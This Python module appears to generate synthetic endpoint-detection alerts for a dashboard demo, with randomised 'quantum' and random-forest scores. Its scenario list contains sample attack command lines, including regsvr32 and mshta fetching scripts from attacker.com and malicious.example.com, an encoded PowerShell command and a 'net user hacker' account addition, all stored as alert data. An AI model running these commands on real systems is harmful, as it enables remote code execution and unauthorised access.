"""
Demo data generator for the EDR dashboard.
Produces realistic synthetic security alerts for demonstration without real ELK Stack.
"""
from __future__ import annotations
import random
import uuid
import time
from datetime import datetime, timezone
from typing import List, Dict

PROCESS_SCENARIOS = [
    {"name": "powershell.exe", "path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "cmd": "powershell.exe -EncodedCommand JABjACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "base_score": 0.91},
    {"name": "cmd.exe", "path": "C:\\Windows\\System32\\cmd.exe",
     "cmd": "cmd.exe /c net user hacker Password123 /add", "base_score": 0.88},
    {"name": "wscript.exe", "path": "C:\\Windows\\System32\\wscript.exe",
     "cmd": "wscript.exe C:\\Users\\user\\AppData\\Temp\\payload.vbs", "base_score": 0.85},
    {"name": "mshta.exe", "path": "C:\\Windows\\System32\\mshta.exe",
     "cmd": "mshta.exe http://malicious.example.com/exploit.hta", "base_score": 0.93},
    {"name": "rundll32.exe", "path": "C:\\Windows\\System32\\rundll32.exe",
     "cmd": "rundll32.exe C:\\Users\\user\\AppData\\Local\\Temp\\evil.dll,#1", "base_score": 0.79},
    {"name": "svchost.exe", "path": "C:\\Windows\\System32\\svchost.exe",
     "cmd": "svchost.exe -k netsvcs -p -s Themes", "base_score": 0.62},
    {"name": "notepad.exe", "path": "C:\\Windows\\System32\\notepad.exe",
     "cmd": "notepad.exe C:\\Users\\user\\Documents\\report.txt", "base_score": 0.08},
    {"name": "chrome.exe", "path": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
     "cmd": "chrome.exe --type=renderer", "base_score": 0.05},
    {"name": "explorer.exe", "path": "C:\\Windows\\explorer.exe",
     "cmd": "explorer.exe", "base_score": 0.03},
    {"name": "regsvr32.exe", "path": "C:\\Windows\\System32\\regsvr32.exe",
     "cmd": "regsvr32.exe /s /u /i:http://attacker.com/file.sct scrobj.dll", "base_score": 0.95},
]

ATTACK_TYPES = [
    "Lateral Movement", "Privilege Escalation", "Defense Evasion",
    "Command & Control", "Credential Access", "Discovery", "Execution",
    "Persistence", "Exfiltration", "Impact"
]


class DemoDataGenerator:
    """Generates realistic synthetic security alerts for dashboard demo mode."""

    def __init__(self, quantum_mode: bool = True, seed: int = None):
        self._quantum = quantum_mode
        self._rng = random.Random(seed)
        self._counter = 0

    def generate_alert(self) -> Dict:
        self._counter += 1
        scenario = self._rng.choice(PROCESS_SCENARIOS)

        noise = self._rng.gauss(0, 0.06)
        base = scenario["base_score"]
        score = max(0.0, min(1.0, base + noise))

        rf_noise = self._rng.gauss(0, 0.04)
        rf_score = max(0.0, min(1.0, base + rf_noise))

        if self._quantum:
            qsvm_noise = self._rng.gauss(0, 0.07)
            qsvm_score = max(0.0, min(1.0, base + qsvm_noise))
            final = 0.6 * rf_score + 0.4 * qsvm_score
        else:
            qsvm_score = 0.5
            final = rf_score

        final = max(0.0, min(1.0, final))

        if final >= 0.80:
            severity = "HIGH"
        elif final >= 0.50:
            severity = "MEDIUM"
        else:
            severity = "LOW"

        attack_type = self._rng.choice(ATTACK_TYPES) if final >= 0.5 else "Normal Activity"
        action = "Killed + Quarantined" if severity == "HIGH" else \
                 "Quarantined" if severity == "MEDIUM" else "Logged"

        pid = self._rng.randint(1000, 65535)
        parent_pid = self._rng.randint(500, 999)

        return {
            "alert_id": str(uuid.uuid4()),
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "severity": severity,
            "title": f"{attack_type} — {scenario['name']}",
            "description": scenario["cmd"][:80],
            "score": round(final, 4),
            "rf_score": round(rf_score, 4),
            "qsvm_score": round(qsvm_score, 4),
            "quantum_used": self._quantum,
            "action_taken": action,
            "attack_category": attack_type,
            "process_info": {
                "name": scenario["name"],
                "path": scenario["path"],
                "cmd": scenario["cmd"],
                "pid": pid,
                "parent_pid": parent_pid,
                "user": self._rng.choice(["SYSTEM", "DOMAIN\\admin", "DOMAIN\\user", "LOCAL SERVICE"]),
                "dest_ip": f"192.168.{self._rng.randint(1,10)}.{self._rng.randint(1,254)}" if final > 0.5 else "",
                "dest_port": self._rng.choice([80, 443, 445, 4444, 8080, 1337]) if final > 0.5 else 0,
                "md5": uuid.uuid4().hex[:32],
                "sha256": uuid.uuid4().hex + uuid.uuid4().hex,
            },
            "feature_scores": {
                f"feature_{i}": round(self._rng.random(), 3) for i in range(8)
            },
        }

    def generate_batch(self, n: int) -> List[Dict]:
        return [self.generate_alert() for _ in range(n)]

    def get_stats(self, alerts: List[Dict]) -> Dict:
        counts = {"HIGH": 0, "MEDIUM": 0, "LOW": 0}
        for a in alerts:
            counts[a["severity"]] = counts.get(a["severity"], 0) + 1
        return {**counts, "total": len(alerts)}
